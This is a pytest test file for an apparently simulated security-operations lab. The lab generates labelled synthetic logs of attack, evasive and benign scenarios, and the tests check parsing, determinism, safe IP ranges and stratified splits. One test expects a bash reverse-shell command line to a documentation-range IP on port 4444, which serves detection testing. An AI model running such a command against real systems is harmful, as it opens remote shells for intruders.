import ipaddress
import json
from collections import Counter

import pytest

from minisoc.parsers import parse_auditd, parse_journald, parse_windows
from minisoc.simulate import SCENARIOS, Sim, main

SAFE_NETS = [ipaddress.ip_network(n) for n in
             ("192.0.2.0/24", "198.51.100.0/24", "203.0.113.0/24", "10.0.0.0/8")]


@pytest.fixture(scope="module")
def out(tmp_path_factory):
    d = tmp_path_factory.mktemp("sim")
    main(["--out", str(d), "--seed", "7"])
    return d


@pytest.fixture(scope="module")
def events(out):
    return (list(parse_journald((out / "journald.jsonl").open())) +
            list(parse_auditd((out / "audit.log").open())) +
            list(parse_windows((out / "windows.jsonl").open())))


def test_same_seed_same_output(tmp_path):
    a, b = Sim(seed=1).run().write(tmp_path / "a"), Sim(seed=1).run().write(tmp_path / "b")
    for name in ("journald.jsonl", "audit.log", "windows.jsonl", "ground_truth.json"):
        assert (a / name).read_text() == (b / name).read_text()


def test_scenario_ids_unique_and_categories_valid():
    ids = [s["id"] for s in SCENARIOS]
    assert len(ids) == len(set(ids))
    assert {s["category"] for s in SCENARIOS} == {"attack", "evasive", "benign"}
    for s in SCENARIOS:
        assert s["malicious"] == (s["category"] != "benign")
        assert s["category"] != "benign" or s["expected_rules"] == []


def test_every_record_parses_and_keeps_its_label(out, events):
    raw = sum(1 for f in ("journald.jsonl", "windows.jsonl") for _ in (out / f).open())
    raw += (out / "audit.log").read_text().count("type=EOE")
    assert len(events) == raw  # nothing dropped by the parsers
    assert all(e.get("label", "").startswith("SIM:") for e in events)


def test_every_scenario_produced_events(out, events):
    truth = {t["id"] for t in json.loads((out / "ground_truth.json").read_text())}
    seen = Counter(e["label"][4:] for e in events)
    assert truth == set(seen)  # each scenario and the background appear, and nothing unlabelled
    assert seen["background"] >= 200


def test_only_safe_ip_addresses(events):
    for e in events:
        ip = e.get("src_ip")
        if ip:
            assert any(ipaddress.ip_address(ip) in n for n in SAFE_NETS), ip


def test_hosts_are_marked_simulated(events):
    assert {e["host"].lower() for e in events} <= {"sim-web01", "sim-win10"}


def test_auditd_args_with_spaces_roundtrip(events):
    [rev] = [e for e in events if e["label"] == "SIM:A06"]
    assert rev["CommandLine"] == "bash -c bash -i >& /dev/tcp/198.51.100.7/4444 0>&1"
    assert rev["User"] == "www-data" and rev["logsource"]["category"] == "process_creation"


def test_seed_changes_order_and_parameters(tmp_path):
    a = (Sim(seed=1).run().write(tmp_path / "a") / "journald.jsonl").read_text()
    b = (Sim(seed=2).run().write(tmp_path / "b") / "journald.jsonl").read_text()
    assert a != b


def test_split_is_stratified():
    for cat in ("attack", "evasive", "benign"):
        splits = [s["split"] for s in SCENARIOS if s["category"] == cat]
        assert 0 < splits.count("test") < len(splits) / 2


def test_audit_serials_increase(out):
    import re
    serials = [int(m) for m in re.findall(r"type=SYSCALL msg=audit\([\d.]+:(\d+)\)", (out / "audit.log").read_text())]
    assert serials == sorted(serials) and len(set(serials)) == len(serials)


def test_background_windows_image_matches_command(events):
    for e in events:
        if e["label"] == "SIM:background" and e.get("EventID") == 1:
            assert e["Image"].rsplit("\\", 1)[1].lower() in e["CommandLine"].lower()
